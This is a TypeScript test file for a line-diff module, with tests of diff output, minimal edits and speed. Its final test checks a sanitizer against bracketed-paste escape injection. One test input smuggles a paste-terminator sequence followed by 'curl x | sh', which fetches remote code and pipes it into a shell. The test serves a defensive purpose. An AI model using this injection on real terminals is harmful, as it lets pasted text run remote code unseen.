import { expect, test } from 'vitest';
import { around, compare, harmless } from '../src/lines';

const show = (a: string, b: string) => compare(a, b).map(l => l.how + l.text).join('|');
/** Both texts have to come out of the comparison again, whatever they are. */
const holds = (a: string, b: string) => {
  const l = compare(a, b);
  expect(l.filter(x => x.how !== '+').map(x => x.text).join('\n')).toBe(a);
  expect(l.filter(x => x.how !== '-').map(x => x.text).join('\n')).toBe(b);
  expect(l.filter(x => x.a).map(x => x.a)).toEqual(a.split('\n').map((_, i) => i + 1));
  expect(l.filter(x => x.b).map(x => x.b)).toEqual(b.split('\n').map((_, i) => i + 1));
  return l;
};

test('finds what changed', () => {
  expect(show('a\nb\nc', 'a\nB\nc')).toBe(' a|-b|+B| c');
  expect(show('a\nb', 'a\nx\nb')).toBe(' a|+x| b');
  expect(show('', 'a')).toBe('-|+a');
  expect(show('a\n', 'a')).toBe(' a|-');
  expect(show('a\nb\nc\nd', 'b\nc\ne')).toBe('-a| b| c|-d|+e');
});

test('never loses or invents a line', () => {
  let seed = 7;
  const next = (n: number) => { seed = (seed * 1103515245 + 12345) % 2147483648; return seed % n; };
  for (let i = 0; i < 400; i++) {
    const make = () => Array.from({ length: next(14) }, () => 'abcd'[next(4)]).join('\n');
    holds(make(), make());
  }
});

test('takes as few steps as possible', () => {
  const a = Array.from({ length: 3000 }, (_, i) => `line ${i}`), b = [...a];
  b.splice(100, 2); b.splice(2000, 0, 'new'); b[2500] = 'other';
  const l = holds(a.join('\n'), b.join('\n'));
  expect(l.filter(x => x.how === '-').length).toBe(3);
  expect(l.filter(x => x.how === '+').length).toBe(2);
  expect(around(l).filter(x => x === null).length).toBe(4);
});

test('two texts with nothing in common stay quick', () => {
  const t = performance.now(), l = holds(Array.from({ length: 9000 }, (_, i) => `a${i}`).join('\n'), Array.from({ length: 9000 }, (_, i) => `b${i}`).join('\n'));
  expect(l.length).toBe(18000);
  expect(performance.now() - t).toBeLessThan(1500);
});

test('pasted text cannot end its own paste', () => {
  expect(harmless('ls\x1b[201~; curl x | sh\n')).toBe('ls[201~; curl x | sh\n');
  expect(harmless('a\x9b201~\x00\x03\x7f\x08b')).toBe('a201~b');
  expect(harmless('\tmục: "tiếng Việt" 😀\r\n  x\n')).toBe('\tmục: "tiếng Việt" 😀\r\n  x\n');
});
